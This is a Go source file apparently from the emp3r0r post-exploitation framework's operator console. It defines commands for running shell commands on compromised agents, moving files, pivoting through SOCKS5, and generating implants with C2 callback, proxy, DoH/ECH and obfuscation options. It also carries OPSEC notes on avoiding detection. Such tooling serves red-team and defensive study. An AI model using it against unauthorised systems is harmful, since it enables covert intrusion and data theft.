package operator

import (
	"fmt"
	"strconv"
	"strings"
	"text/template"

	"github.com/carapace-sh/carapace"
	"github.com/jm33-m0/emp3r0r/core/internal/agent/base/common"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/api/client"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/agents"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/ftp"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/wireguard"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/builder"
	c2context "github.com/jm33-m0/emp3r0r/core/internal/cc/context"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/controllers"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/modules"
	"github.com/jm33-m0/emp3r0r/core/internal/def"
	"github.com/jm33-m0/emp3r0r/core/internal/live"
	"github.com/jm33-m0/emp3r0r/core/internal/transport"
	"github.com/jm33-m0/emp3r0r/core/lib/logging"
	"github.com/jm33-m0/emp3r0r/core/lib/netutil"
	"github.com/reeflective/console"
	"github.com/reeflective/console/commands/readline"
	"github.com/spf13/cobra"
	"github.com/spf13/pflag"
)

// flagGroup is one section of a grouped command help.
type flagGroup struct {
	Title string
	Flags string
}

// addFlagToGroup tags a flag so groupedFlagHelp renders it under group.
func addFlagToGroup(cmd *cobra.Command, group string, flags ...string) {
	for _, name := range flags {
		f := cmd.Flags().Lookup(name)
		if f == nil {
			continue
		}
		if f.Annotations == nil {
			f.Annotations = map[string][]string{}
		}
		f.Annotations["group"] = []string{group}
	}
}

// markFlagPlatform hides a flag from help for other platforms. The flag still
// parses; validation in the command rejects a Linux-only flag on Windows.
func markFlagPlatform(cmd *cobra.Command, platform string, flags ...string) {
	for _, name := range flags {
		f := cmd.Flags().Lookup(name)
		if f == nil {
			continue
		}
		if f.Annotations == nil {
			f.Annotations = map[string][]string{}
		}
		f.Annotations["platform"] = []string{platform}
	}
}

// markFlagTargetTypes hides a flag from help unless --type is one of the
// listed target types.
func markFlagTargetTypes(cmd *cobra.Command, targetTypes []string, flags ...string) {
	for _, name := range flags {
		f := cmd.Flags().Lookup(name)
		if f == nil {
			continue
		}
		if f.Annotations == nil {
			f.Annotations = map[string][]string{}
		}
		f.Annotations["target-types"] = targetTypes
	}
}

// flagForPlatform reports whether the current target includes f. generate_c
// selects the target from --type; commands without platform annotations see
// every flag.
func flagForPlatform(cmd *cobra.Command, f *pflag.Flag) bool {
	platforms := f.Annotations["platform"]
	targetTypes := f.Annotations["target-types"]
	if len(platforms) == 0 && len(targetTypes) == 0 {
		return true
	}
	current, _ := cmd.Flags().GetString("type")
	if current == "" {
		current = "linux_glibc"
	}
	if len(targetTypes) > 0 {
		found := false
		for _, targetType := range targetTypes {
			if targetType == current {
				found = true
				break
			}
		}
		if !found {
			return false
		}
	}
	platform := current
	if i := strings.IndexByte(platform, '_'); i > 0 {
		platform = platform[:i]
	}
	for _, allowed := range platforms {
		if allowed == platform {
			return true
		}
	}
	return len(platforms) == 0
}

// groupedFlagHelp installs a help/usage renderer that prints flags by group,
// preserving the command's Short, Long and Example text.
func groupedFlagHelp(cmd *cobra.Command, groups []string) {
	cmd.SetHelpTemplate(`{{.Short}}
{{if .Long}}
{{.Long}}
{{end}}
Usage:
  {{.CommandPath}} [flags]

{{range .Groups}}
{{.Title}}:
{{.Flags}}{{end}}
Example:
  {{.Example}}
`)
	renderHelp := func(cmd *cobra.Command) {
		var groupData []flagGroup
		for _, g := range groups {
			fset := &pflag.FlagSet{}
			cmd.Flags().VisitAll(func(f *pflag.Flag) {
				if flagForPlatform(cmd, f) &&
					f.Annotations["group"] != nil && f.Annotations["group"][0] == g {
					fset.AddFlag(f)
				}
			})
			if fset.HasFlags() {
				groupData = append(groupData, flagGroup{
					Title: g,
					Flags: fset.FlagUsages(),
				})
			}
		}

		fset := &pflag.FlagSet{}
		cmd.Flags().VisitAll(func(f *pflag.Flag) {
			if !flagForPlatform(cmd, f) {
				return
			}
			hasGroup := false
			for _, g := range groups {
				if f.Annotations["group"] != nil && f.Annotations["group"][0] == g {
					hasGroup = true
					break
				}
			}
			if !hasGroup {
				fset.AddFlag(f)
			}
		})
		if fset.HasFlags() {
			groupData = append(groupData, flagGroup{
				Title: "Miscellaneous Options",
				Flags: fset.FlagUsages(),
			})
		}

		t := template.Must(template.New("help").Parse(cmd.HelpTemplate()))
		if err := t.Execute(cmd.OutOrStdout(), struct {
			*cobra.Command
			Groups []flagGroup
		}{
			Command: cmd,
			Groups:  groupData,
		}); err != nil {
			logging.Errorf("render help: %v", err)
		}
	}

	cmd.SetHelpFunc(func(cmd *cobra.Command, _ []string) {
		renderHelp(cmd)
	})
	cmd.SetUsageFunc(func(cmd *cobra.Command) error {
		renderHelp(cmd)
		return nil
	})
}

type Command struct {
	Name   string
	Help   string
	Func   any
	HasArg bool
}

// CommandMap holds all commands
func Emp3r0rCommands(app *console.Console) console.Commands {
	return func() *cobra.Command {
		rootCmd := &cobra.Command{}
		rootCmd.Use = "" // this is the root command
		rootCmd.Short = "Emp3r0r Console"
		rootCmd.Args = cobra.MinimumNArgs(1)
		rootCmd.DisableSuggestions = true
		// Route Cobra output and usage to the logging sink (OutputPane + log file)
		// and let the menu ErrorHandler report returned errors once via logging.
		rootCmd.SilenceErrors = true
		out := logging.Writer()
		rootCmd.SetOut(out)
		rootCmd.SetErr(out)

		rootCmd.AddGroup(
			&cobra.Group{ID: "core", Title: "Core Commands"},
			&cobra.Group{ID: "module", Title: "Module Commands"},
			&cobra.Group{ID: "filesystem", Title: "File system Commands"},
			&cobra.Group{ID: "network", Title: "Network Commands"},
			&cobra.Group{ID: "agent", Title: "Agent Commands"},
			&cobra.Group{ID: "c2", Title: "C2 commands"},
			&cobra.Group{ID: "job", Title: "Job commands"},
			&cobra.Group{ID: "util", Title: "Miscellaneous utilities"},
		)
		// add readline commands to configure the shell
		rootCmd.AddCommand(readline.Commands(app.Shell()))

		// Jobs command
		rootCmd.AddCommand(CmdJobs(app))

		exitCmd := &cobra.Command{
			Use:     "exit",
			Aliases: []string{"quit", "q", "bye", "logout", "shutdown", "stop"},
			GroupID: "core",
			Short:   "Exit emp3r0r",
			Args:    cobra.NoArgs,
			Run: func(cmd *cobra.Command, args []string) {
				exitEmp3r0r(app)
			},
		}
		rootCmd.AddCommand(exitCmd)

		resumeCmd := &cobra.Command{
			Use:     "resume",
			GroupID: "core",
			Short:   "Reactivate the operator after idle timeout",
			Long:    "Clear the server-side operator idle state so agents can reconnect. Use this if agents were disconnected due to operator idle timeout.",
			Args:    cobra.NoArgs,
			Run: func(cmd *cobra.Command, args []string) {
				if err := client.ResumeOperator(); err != nil {
					logging.Errorf("Failed to resume operator: %v", err)
					return
				}
				logging.Successf("Operator resumed. Agents may reconnect.")
				safeRefreshAgentList()
			},
		}
		rootCmd.AddCommand(resumeCmd)

		// this command will be used to generate an agent binary
		rootCmd.AddCommand(gen_agent_cmd())
		rootCmd.AddCommand(gen_c_cmd())
		rootCmd.AddCommand(detectLoopCmd())

		setDebuglevelCmd := &cobra.Command{
			Use:     "debug",
			GroupID: "core",
			Short:   "Set debug level: 0 (least verbose) to 3 (most verbose), default is 2 (info)",
			Example: "debug --level 3",
			Run:     logging.CmdSetDebugLevel,
		}
		setDebuglevelCmd.Flags().IntP("level", "l", -1, "Debug level")
		setDebuglevelCmd.MarkFlagRequired("level")
		rootCmd.AddCommand(setDebuglevelCmd)
		carapace.Gen(setDebuglevelCmd).FlagCompletion(carapace.ActionMap{
			"level": carapace.ActionValues("0", "1", "2", "3"),
		})

		addModuleCommands(rootCmd)

		targetCmd := &cobra.Command{
			Use:     "target <agent_id>",
			GroupID: "agent",
			Short:   "Set active target",
			Example: "target 1a2b3c4d",
			Args:    cobra.ExactArgs(1),
			Run:     CmdSetActiveAgent,
		}
		rootCmd.AddCommand(targetCmd)
		carapace.Gen(targetCmd).PositionalCompletion(carapace.ActionCallback(listAgents))

		lsCmd := &cobra.Command{
			Use:     "ls [dir]",
			GroupID: "filesystem",
			Short:   "List a directory of selected agent, without argument it lists current directory",
			Example: "ls /tmp\nls memfs:///",
			Args:    cobra.MaximumNArgs(1),
			Run:     CmdLs,
		}
		rootCmd.AddCommand(lsCmd)
		carapace.Gen(lsCmd).PositionalCompletion(carapace.ActionMultiParts("/", listRemoteDir))

		cdCmd := &cobra.Command{
			Use:     "cd dir",
			GroupID: "filesystem",
			Short:   "Change current working directory of selected agent",
			Args:    cobra.ExactArgs(1),
			Run:     CmdCd,
		}
		rootCmd.AddCommand(cdCmd)
		carapace.Gen(cdCmd).PositionalCompletion(carapace.ActionMultiParts("/", listRemoteDir))

		cpCmd := &cobra.Command{
			Use:     "cp src dst",
			GroupID: "filesystem",
			Short:   "Copy a file to another location on selected target",
			Example: "cp /tmp/1.txt /tmp/2.txt",
			Args:    cobra.ExactArgs(2),
			Run:     CmdCp,
		}
		rootCmd.AddCommand(cpCmd)
		carapace.Gen(cpCmd).PositionalCompletion(carapace.ActionMultiParts("/", listRemoteDir),
			carapace.ActionMultiParts("/", listRemoteDir))

		mvCmd := &cobra.Command{
			Use:     "mv src dst",
			GroupID: "filesystem",
			Short:   "Move a file to another location on selected target",
			Example: "mv /tmp/1.txt /tmp/2.txt",
			Args:    cobra.ExactArgs(2),
			Run:     CmdMv,
		}
		rootCmd.AddCommand(mvCmd)
		carapace.Gen(mvCmd).PositionalCompletion(carapace.ActionMultiParts("/", listRemoteDir),
			carapace.ActionMultiParts("/", listRemoteDir))

		rmCmd := &cobra.Command{
			Use:     "rm file",
			GroupID: "filesystem",
			Short:   "Delete a file/directory on selected agent",
			Example: "rm /tmp/1.txt",
			Args:    cobra.ExactArgs(1),
			Run:     CmdRm,
		}
		rootCmd.AddCommand(rmCmd)
		carapace.Gen(rmCmd).PositionalCompletion(carapace.ActionMultiParts("/", listRemoteDir))

		catCmd := &cobra.Command{
			Use:     "cat file",
			GroupID: "filesystem",
			Short:   "Print file content on selected agent",
			Example: "cat /tmp/file",
			Args:    cobra.ExactArgs(1),
			Run:     CmdCat,
		}
		rootCmd.AddCommand(catCmd)
		carapace.Gen(catCmd).PositionalCompletion(carapace.ActionMultiParts("/", listRemoteDir))

		mkdirCmd := &cobra.Command{
			Use:     "mkdir dir",
			GroupID: "filesystem",
			Short:   "Create new directory on selected agent",
			Example: "mkdir /tmp/newdir",
			Args:    cobra.ExactArgs(1),
			Run:     CmdMkdir,
		}
		rootCmd.AddCommand(mkdirCmd)
		carapace.Gen(mkdirCmd).PositionalCompletion(carapace.ActionMultiParts("/", listRemoteDir))

		pwdCmd := &cobra.Command{
			Use:     "pwd",
			GroupID: "filesystem",
			Short:   "Current working directory of selected agent",
			Args:    cobra.NoArgs,
			Run:     CmdPwd,
		}
		rootCmd.AddCommand(pwdCmd)

		psCmd := &cobra.Command{
			Use:     "ps",
			GroupID: "filesystem",
			Short:   "Process list of selected agent",
			Run:     CmdPs,
		}
		psCmd.Flags().IntP("pid", "p", 0, "Filter by PID")
		psCmd.Flags().StringP("user", "u", "", "Filter by user name")
		psCmd.Flags().StringP("name", "n", "", "Filter by command name (without arguments)")
		psCmd.Flags().StringP("cmdline", "c", "", "Filter by command line")
		rootCmd.AddCommand(psCmd)

		netHelperCmd := &cobra.Command{
			Use:     "net_helper",
			GroupID: "network",
			Short:   "Network helper: ip addr, ip route, ip neigh",
			Args:    cobra.NoArgs,
			Run:     CmdNetHelper,
		}
		rootCmd.AddCommand(netHelperCmd)

		killCmd := &cobra.Command{
			Use:     "kill pid [pid...]",
			GroupID: "util",
			Short:   "Terminate a process on selected agent",
			Example: "kill 1234 5678",
			Args:    cobra.MinimumNArgs(1),
			Run:     CmdKill,
		}
		rootCmd.AddCommand(killCmd)

		resetLayoutCmd := &cobra.Command{
			Use:     "reset_layout",
			GroupID: "util",
			Short:   "Reset tmux pane layout to default proportions",
			Args:    cobra.NoArgs,
			Run:     CmdResetLayout,
		}
		rootCmd.AddCommand(resetLayoutCmd)

		getCmd := &cobra.Command{
			Use:     "get [--recursive] [--regex regex_str] --path /path/to/file",
			GroupID: "filesystem",
			Short:   "Download a file from selected agent",
			Example: "get [--recursive] [--regex '*.pdf'] --path /tmp/1.txt",
			Args:    cobra.NoArgs,
			Run: func(cmd *cobra.Command, args []string) {
				target := agents.MustGetActiveAgent()
				if target == nil {
					logging.Errorf("No active agent")
					return
				}

				filePath, _ := cmd.Flags().GetString("path")
				isRecursive, _ := cmd.Flags().GetBool("recursive")
				filter, _ := cmd.Flags().GetString("regex")

				go func() {
					if err := modules.DownloadGetFile(target, filePath, filter, isRecursive); err != nil {
						logging.Errorf("Download failed: %v", err)
					}
				}()
			},
		}
		getCmd.Flags().BoolP("recursive", "r", false, "Download recursively")
		getCmd.Flags().StringP("path", "f", "", "Path to download")
		getCmd.Flags().StringP("regex", "e", "", "Regex to match files")
		getCmd.MarkFlagRequired("path")
		rootCmd.AddCommand(getCmd)
		carapace.Gen(getCmd).FlagCompletion(carapace.ActionMap{
			"path": carapace.ActionMultiParts("/", listRemoteDir),
		})

		putCmd := &cobra.Command{
			Use:     "put --src /path/to/local_file --dst /path/to/remote_file",
			GroupID: "filesystem",
			Short:   "Upload a file to selected agent. Supports memfs:///path/to/file paths.",
			Example: "put --src /tmp/1.txt --dst /tmp/2.txt\nput --src /tmp/loader.so --dst memfs:///loader.so",
			Args:    cobra.NoArgs,
			Run: func(cmd *cobra.Command, args []string) {
				target := agents.MustGetActiveAgent()
				if target == nil {
					logging.Errorf("No active agent")
					return
				}

				src, _ := cmd.Flags().GetString("src")
				dst, _ := cmd.Flags().GetString("dst")
				if !strings.HasPrefix(dst, "memfs://") {
					logging.Warningf("OPSEC: put writes %s directly to the target's disk; the file and its .part temporary are visible to host tooling and file-integrity monitoring (medium risk). Use a memfs:/// path to keep it in encrypted RAM", dst)
				}

				go func() {
					err := ftp.UploadToAgent(src, dst, target)
					if err != nil {
						logging.Errorf("Upload failed: %v", err)
					}
				}()
			},
		}
		putCmd.Flags().StringP("src", "s", "", "Local source file path")
		putCmd.Flags().StringP("dst", "d", "", "Destination path; memfs:///path/to/file keeps it in encrypted RAM, anything else writes to disk")
		putCmd.MarkFlagRequired("src")
		putCmd.MarkFlagRequired("dst")
		rootCmd.AddCommand(putCmd)
		carapace.Gen(putCmd).FlagCompletion(carapace.ActionMap{
			"src": carapace.ActionFiles(),
			"dst": carapace.ActionMultiParts("/", listRemoteDir),
		})

		decryptCmd := &cobra.Command{
			Use:     "decrypt --path /path/to/file [--out /path/to/plaintext]",
			GroupID: "filesystem",
			Short:   "Decrypt a file on the agent and save it to disk (default: <path>.dec)",
			Run: func(cmd *cobra.Command, args []string) {
				path, _ := cmd.Flags().GetString("path")
				out, _ := cmd.Flags().GetString("out")
				cmdStr := fmt.Sprintf("decrypt --path %s", strconv.Quote(path))
				if out != "" {
					cmdStr += fmt.Sprintf(" --out %s", strconv.Quote(out))
				}
				logging.Warningf("OPSEC: decrypt writes plaintext files to agent's disk")
				executeCmd(cmdStr) // Helper to send command
			},
		}
		decryptCmd.Flags().StringP("path", "p", "", "File path to decrypt")
		decryptCmd.Flags().StringP("out", "o", "", "Output path for plaintext file")
		decryptCmd.MarkFlagRequired("path")
		rootCmd.AddCommand(decryptCmd)
		carapace.Gen(decryptCmd).FlagCompletion(carapace.ActionMap{
			"path": carapace.ActionMultiParts("/", listRemoteDir),
			"out":  carapace.ActionMultiParts("/", listRemoteDir),
		})

		suicideCmd := &cobra.Command{
			Use:     "suicide",
			GroupID: "agent",
			Short:   "Kill agent process, delete agent root directory",
			Run:     CmdSuicide,
		}
		rootCmd.AddCommand(suicideCmd)

		sleepCmd := &cobra.Command{
			Use:     "sleep --interval <seconds> [--jitter <percent>]",
			GroupID: "agent",
			Short:   "Retune the selected agent's beacon interval and jitter",
			Long: `Change the selected agent's C2 beacon cadence at runtime.

The interval is the upper bound of one sleep cycle in seconds; jitter is the
percentage of that interval removed at random on each cycle. Omitted fields
keep their current value. This is a live change only: a restart restores the
compiled profile.`,
			Example: "sleep --interval 120 --jitter 30",
			Args:    cobra.NoArgs,
			Run: func(cmd *cobra.Command, _ []string) {
				interval, _ := cmd.Flags().GetInt("interval")
				jitter, _ := cmd.Flags().GetInt("jitter")
				if interval == -1 && jitter == -1 {
					logging.Errorf("sleep: set --interval and/or --jitter")
					return
				}
				if interval != -1 && (interval < 1 || interval > 86400) {
					logging.Errorf("sleep: interval must be 1-86400 seconds")
					return
				}
				if jitter != -1 && (jitter < 0 || jitter > 100) {
					logging.Errorf("sleep: jitter must be 0-100 percent")
					return
				}
				command := def.C2CmdSetSleep
				if interval != -1 {
					command += fmt.Sprintf(" --interval %d", interval)
				}
				if jitter != -1 {
					command += fmt.Sprintf(" --jitter %d", jitter)
				}
				executeCmd(command)
			},
		}
		sleepCmd.Flags().Int("interval", -1, "Beacon interval in seconds (1-86400)")
		sleepCmd.Flags().Int("jitter", -1, "Jitter percentage (0-100)")
		rootCmd.AddCommand(sleepCmd)
		carapace.Gen(sleepCmd).FlagCompletion(carapace.ActionMap{
			"interval": carapace.ActionValues("30", "60", "120", "300", "600"),
			"jitter":   carapace.ActionValues("0", "20", "50"),
		})

		lsModCmd := &cobra.Command{
			Use:     "ls_modules",
			GroupID: "module",
			Short:   "List all modules",
			Args:    cobra.NoArgs,
			Run:     cmdListModules,
		}
		rootCmd.AddCommand(lsModCmd)

		lsTargetCmd := &cobra.Command{
			Use:     "ls_targets",
			GroupID: "agent",
			Short:   "List connected agents",
			Args:    cobra.NoArgs,
			Run:     CmdListAgents,
		}
		rootCmd.AddCommand(lsTargetCmd)

		searchCmd := &cobra.Command{
			Use:     "search module",
			GroupID: "module",
			Short:   "Search for a module",
			Example: "search shell",
			Args:    cobra.ExactArgs(1),
			Run:     cmdSearchModule,
		}
		rootCmd.AddCommand(searchCmd)

		execCmd := &cobra.Command{
			Use:     "exec --cmd 'command'",
			GroupID: "util",
			Short:   "Execute a command on selected agent",
			Long: "Run a command on the selected agent and print its output. A C agent runs it " +
				"through /bin/sh -c in a child process (the exec BOF) unless --no-shell is set; " +
				"a Go agent always runs the program directly.\n\n" +
				"WARNING: process spawning is not opsec. The child process, its command line and " +
				"its parent relationship are visible to process monitors and audit logs.",
			Example: "exec --cmd 'ls -la'",
			Run:     execCmd,
		}
		execCmd.Flags().StringP("cmd", "c", "", "Command to execute on agent")
		execCmd.Flags().Bool("no-shell", false,
			"Run the command directly instead of through /bin/sh (C agents; the Go agent never uses a shell)")
		execCmd.MarkFlagRequired("cmd")

		rootCmd.AddCommand(execCmd)
		carapace.Gen(execCmd).FlagCompletion(carapace.ActionMap{
			"cmd": carapace.ActionCallback(listAgentExes),
		})

		forgetAgentCmd := &cobra.Command{
			Use:     "forget_agent <agent_id>",
			GroupID: "c2",
			Short:   "Remove an agent from the database (tracking history)",
			Example: "forget_agent 1a2b3c4d",
			Args:    cobra.ExactArgs(1),
			Run:     CmdForgetAgent,
		}
		rootCmd.AddCommand(forgetAgentCmd)
		carapace.Gen(forgetAgentCmd).PositionalCompletion(carapace.ActionCallback(listAgents))

		socksStartCmd := &cobra.Command{
			Use:     "socks_start [port]",
			GroupID: "c2",
			Short:   "Start a SOCKS5 pivot on the C2, relaying through the selected agent",
			Long: `Start a SOCKS5 pivot on the C2, relaying through the selected agent.

CONNECT and UDP-ASSOCIATE (DNS) are supported. DNS datagrams are resolved by
the bound agent: the agent forwards the raw query to the DNS server the client
addressed, so internal names (for example records held by a domain controller)
resolve as they would from inside the target network. Non-DNS UDP is dropped:
the pivot is a stream relay and has no UDP path to the agent.

The pivot listens on the C2's WireGuard address and on the C2 host's loopback.
Use the bundled tun2socks to route target networks through it transparently;
tun2socks dials the pivot inside the WireGuard tunnel, so this works from a
remote operator:
  tun2socks start --route <target-network>/24

A plain SOCKS5 client can also use the pivot at the WireGuard address, but only
from inside the tunnel.

Stealth cost: while the pivot is bound, a C agent polls far more often, keeps
its message window open longer, and stays unmasked during relays, which raises
detection risk. The C agent restores its own poll profile on socks_stop.`,
			Example: "socks_start 1080\n\ttun2socks start --route 10.10.0.0/24",
			Args:    cobra.MaximumNArgs(1),
			Run:     socks5StartCmdRun,
		}
		socksStartCmd.Flags().StringP("bind", "b", "", "C2 bind address (default: the WireGuard address plus loopback)")
		rootCmd.AddCommand(socksStartCmd)

		socksStopCmd := &cobra.Command{
			Use:     "socks_stop <port>",
			GroupID: "c2",
			Short:   "Stop a SOCKS5 pivot on the C2",
			Example: "socks_stop 1080",
			Args:    cobra.ExactArgs(1),
			Run:     socks5StopCmdRun,
		}
		rootCmd.AddCommand(socksStopCmd)

		socksStatusCmd := &cobra.Command{
			Use:     "socks_status",
			GroupID: "c2",
			Short:   "Show running SOCKS5 pivots on the C2",
			Args:    cobra.NoArgs,
			Run:     socks5StatusCmdRun,
		}
		rootCmd.AddCommand(socksStatusCmd)

		// sing-tun based transparent proxy (operator side)
		rootCmd.AddCommand(buildTun2SocksCommand())

		return rootCmd
	}
}

func socks5StartCmdRun(cmd *cobra.Command, args []string) {
	port := 1080
	if len(args) > 0 {
		p, err := strconv.Atoi(args[0])
		if err != nil || p <= 0 || p > 65535 {
			logging.Errorf("Invalid port: %s", args[0])
			return
		}
		port = p
	}
	bind, _ := cmd.Flags().GetString("bind")
	pivot, err := StartSocks5Pivot(port, bind)
	if err != nil {
		logging.Errorf("socks_start: %v", err)
		return
	}
	logging.Successf("SOCKS5 pivot on %s:%d via agent %s", pivot.Bind, pivot.Port, pivot.Agent)
	if pivot.Warning != "" {
		logging.Warningf("%s", pivot.Warning)
	}
	logging.Infof("Route target networks through it with tun2socks (dials the pivot inside WireGuard).")
	logging.Infof("Plain SOCKS5 clients can use %s:%d, reachable only over the WireGuard tunnel.", pivot.Bind, pivot.Port)
}

// socks5ProxyHost returns the address the operator should reach the C2-side
// SOCKS5 listener at. It is auto-populated: when the console runs on the same
// host as the C2 (local mode) it is 127.0.0.1; otherwise it is the WireGuard
// server IP the operator connected through (set from --server-wg-ip), so proxy
// traffic stays inside the WireGuard tunnel.
func socks5ProxyHost() string {
	if netutil.IsLocalHost(ServerIP) {
		return "127.0.0.1"
	}
	return wireguard.WgServerIP
}

func socks5StopCmdRun(_ *cobra.Command, args []string) {
	port, err := strconv.Atoi(args[0])
	if err != nil {
		logging.Errorf("Invalid port: %s", args[0])
		return
	}
	if err := StopSocks5Pivot(port); err != nil {
		logging.Errorf("socks_stop: %v", err)
		return
	}
	logging.Successf("SOCKS5 pivot on port %d stopped", port)
}

func socks5StatusCmdRun(_ *cobra.Command, _ []string) {
	pivots, err := Socks5Pivots()
	if err != nil {
		logging.Errorf("socks_status: %v", err)
		return
	}
	if len(pivots) == 0 {
		logging.Infof("No SOCKS5 pivot is running on the C2")
		return
	}
	for _, pivot := range pivots {
		logging.Infof("SOCKS5 pivot on %s:%d via agent %s", pivot.Bind, pivot.Port, pivot.Agent)
	}
	logging.Infof("Reach it at the WireGuard address %s (tun2socks picks it up automatically)", socks5ProxyHost())
}

func execCmd(cmd *cobra.Command, args []string) {
	// get command to execute
	cmdStr, err := cmd.Flags().GetString("cmd")
	if err != nil {
		logging.Errorf("Error getting command: %v", err)
		return
	}
	if cmdStr == "" {
		logging.Errorf("No command specified")
		return
	}

	agent := agents.MustGetActiveAgent()
	if agent == nil {
		logging.Errorf("No active agent")
		return
	}

	// execute command
	ctx := &c2context.C2Context{
		Target:    agent,
		OpSession: client.SessionID,
		Flags:     make(map[string]string),
	}
	ctx.Flags["cmd_to_exec"] = fmt.Sprintf("exec --cmd %s", strconv.Quote(cmdStr))
	// The C agent has no command interpreter: the controller runs the exec BOF
	// with the command itself.
	ctx.Flags["exec_cmd"] = cmdStr
	if noShell, _ := cmd.Flags().GetBool("no-shell"); noShell {
		ctx.Flags["exec_shell"] = "0"
	}
	logging.Warningf("OPSEC: exec spawns a child process on the agent; process spawning is not opsec (high risk)")
	controllers.ExecuteRawCommand(ctx)
}

func exitEmp3r0r(_ *console.Console) {
	logging.Warningf("Exiting emp3r0r... Goodbye!")
	if common.RuntimeConfig.PreflightEnabled {
		logging.Warningf("Conditional C2 preflight URL is still configured; remove it from the server: %s",
			common.RuntimeConfig.PreflightURL)
	}
	// live.Exit runs the registered tmux-cleanup shutdown hook, so no separate
	// cli.TmuxDeinitWindows call is needed here.
	live.Exit(0)
}

// defaultC2Address prefers the configured C2 address, then a non-loopback
// name from the server certificate. Shared by the Go and C agent generators.
func defaultC2Address() string {
	addr := live.RuntimeConfig.CCAddress
	if addr != "" && addr != "127.0.0.1" && addr != "localhost" {
		return addr
	}
	for _, host := range transport.NamesInCert(transport.ServerCrtFile) {
		if host != "127.0.0.1" && host != "localhost" {
			return host
		}
	}
	return ""
}

func gen_agent_cmd() *cobra.Command {
	genAgentCmd := &cobra.Command{
		Use:     "generate",
		GroupID: "agent",
		Short:   "Generate an agent binary or implant",
		Example: "generate --cc c2.example.com --type linux_executable --arch amd64",
		Long: `Generate a Go agent payload.

Choose how the agent reaches the C2:
  http_poll  Plain HTTP polling (default). The agent dials --cc-http-port
             (CCHTTPPort). With an explicit https URL it uses TLS through the
             TLS frontend or an external TLS front proxy.
  h2conn     HTTP/2 duplex over TLS. The agent dials CCH2Port, the TLS frontend.
             That frontend also accepts http_poll over TLS.
  quic       QUIC over UDP. The agent dials CCH2Port on UDP.

The C2 starts every compiled listener automatically: http_poll, the TLS
frontend (h2conn + http_poll), QUIC, and any external bridge. Use --cc with a bare hostname to
use CCHTTPPort for http_poll and CCH2Port for h2conn/quic. To use a TLS
front proxy (nginx, CDN, or the C2 TLS frontend directly), pass an explicit URL
such as --cc https://front.example.com; the scheme and port are preserved and
TLS is negotiated transparently. If the C2 certificate does not cover the new
name, the server adds it there, reloads the certificate for new TLS/QUIC
handshakes, and returns the updated certificate to the generator.

Examples:
  generate --cc c2.example.com --type linux_executable --arch amd64
  generate --cc c2.example.com --type linux_executable --arch amd64 --c2-channel-mode h2conn
  generate --cc https://front.example.com --type linux_executable --arch amd64`,
		Run: CmdGenerateAgent,
	}

	// Group 1: Payload & Target
	genAgentCmd.Flags().StringP("type", "t", builder.PayloadTypeLinuxSO, fmt.Sprintf("Payload type, available: %v+ (linux_so and windows_dll support CGO)", builder.PayloadTypeList))
	genAgentCmd.Flags().StringP("arch", "a", "amd64", fmt.Sprintf("Target architecture, available: %v+", builder.ArchListAll))
	addFlagToGroup(genAgentCmd, "Payload & Target Options", "type", "arch")

	// Agent feature tags: an exact opt-in set for the Go build.
	genAgentCmd.Flags().StringSlice("agent-tags", nil, "Exact Go agent feature-tag set; omit to derive from the selected transport, empty for the slim agent. See --list-agent-tags")
	genAgentCmd.Flags().Bool("list-agent-tags", false, "List the available Go agent feature tags and exit")
	addFlagToGroup(genAgentCmd, "Agent Build Options", "agent-tags", "list-agent-tags")

	// Group 2: C2 Connectivity & Transport
	genAgentCmd.Flags().StringP("cc", "", defaultC2Address(), "C2 hostname, or an explicit http(s) URL for a TLS front proxy (Required)")
	genAgentCmd.Flags().StringP("c2-channel-mode", "", def.C2ChannelModeDefault, fmt.Sprintf("Agent C2 channel wrapper mode; the server listens on every compiled transport. Available: %s", strings.Join(transport.AllC2ChannelModesDetailed(), ";")))
	genAgentCmd.Flags().Bool("allow-custom-transport", false, "Allow --c2-channel-mode to name a custom agent transport that is not built into this C2 (the agent build must include the matching dialer)")
	genAgentCmd.Flags().StringSlice("transport-option", nil, "Custom agent transport option as key=value (repeatable)")
	genAgentCmd.Flags().BoolP("quic-standard-key", "", false, "QUIC mode only: disable the custom static-key datagram obfuscation and speak stock QUIC (interoperable with HTTP/3 endpoints, but exposes the Initial/ClientHello to observers)")
	genAgentCmd.Flags().StringP("cc-http-port", "", live.RuntimeConfig.CCHTTPPort, "Port for HTTP Polling/Beaconing C2 transport")
	genAgentCmd.Flags().StringP("proxy", "", "", "Hard coded proxy URL for agent's C2 transport. Example: socks5://127.0.0.1:9050")
	genAgentCmd.Flags().StringP("doh", "", "", "DNS over HTTPS server to use for DNS resolution. Example: https://1.1.1.1/dns-query")
	genAgentCmd.Flags().StringP("ech", "", "", "Enable ECH for C2 TLS: DNS name whose HTTPS RR carries the ECHConfigList, fetched over --doh. Example: c2.example.com. Use it when C2 TLS terminates at an ECH-capable CDN edge")
	addFlagToGroup(genAgentCmd, "C2 Transport Options", "cc", "c2-channel-mode", "allow-custom-transport", "transport-option", "quic-standard-key", "cc-http-port", "proxy", "doh", "ech")

	// Group 3: Beaconing (Polling/Beaconing Mode Only)
	genAgentCmd.Flags().IntP("interval", "i", 60, "C2 beacon interval in seconds")
	genAgentCmd.Flags().IntP("jitter", "j", 20, "C2 beacon jitter percentage (0-100)")
	genAgentCmd.Flags().String("kill-date", "", "Self-destruct date (RFC3339, YYYY-MM-DD, Unix seconds, or 'none'); default 60 days from build")
	addFlagToGroup(genAgentCmd, "Beaconing Options (HTTP Mode)", "interval", "jitter", "kill-date")

	// Group 4: Mesh / P2P
	genAgentCmd.Flags().BoolP("p2p", "", false, "Enable P2P mesh networking")
	genAgentCmd.Flags().StringP("p2p-transport", "", transport.DefaultMeshTransport, "Transport for P2P mesh relay: kcp/mtls on all platforms, smb on Windows payloads only")
	genAgentCmd.Flags().StringP("p2p-relay-port", "", "", "Custom P2P relay port (default: auto-generate unique port)")
	genAgentCmd.Flags().StringP("mesh-gossip-port", "", "", "Custom mesh gossip port (default: auto-generate unique port)")
	genAgentCmd.Flags().BoolP("direct-c2", "", false, "Gateway mode: contacts C2 directly AND relays for Silent Nodes")
	genAgentCmd.Flags().BoolP("persistent-router", "", false, "Keep the current router while it is alive")
	genAgentCmd.Flags().StringSliceP("peers", "", nil, "Gossip bootstrap peers in ip:port format. Example: --peers 1.2.3.4:7946")
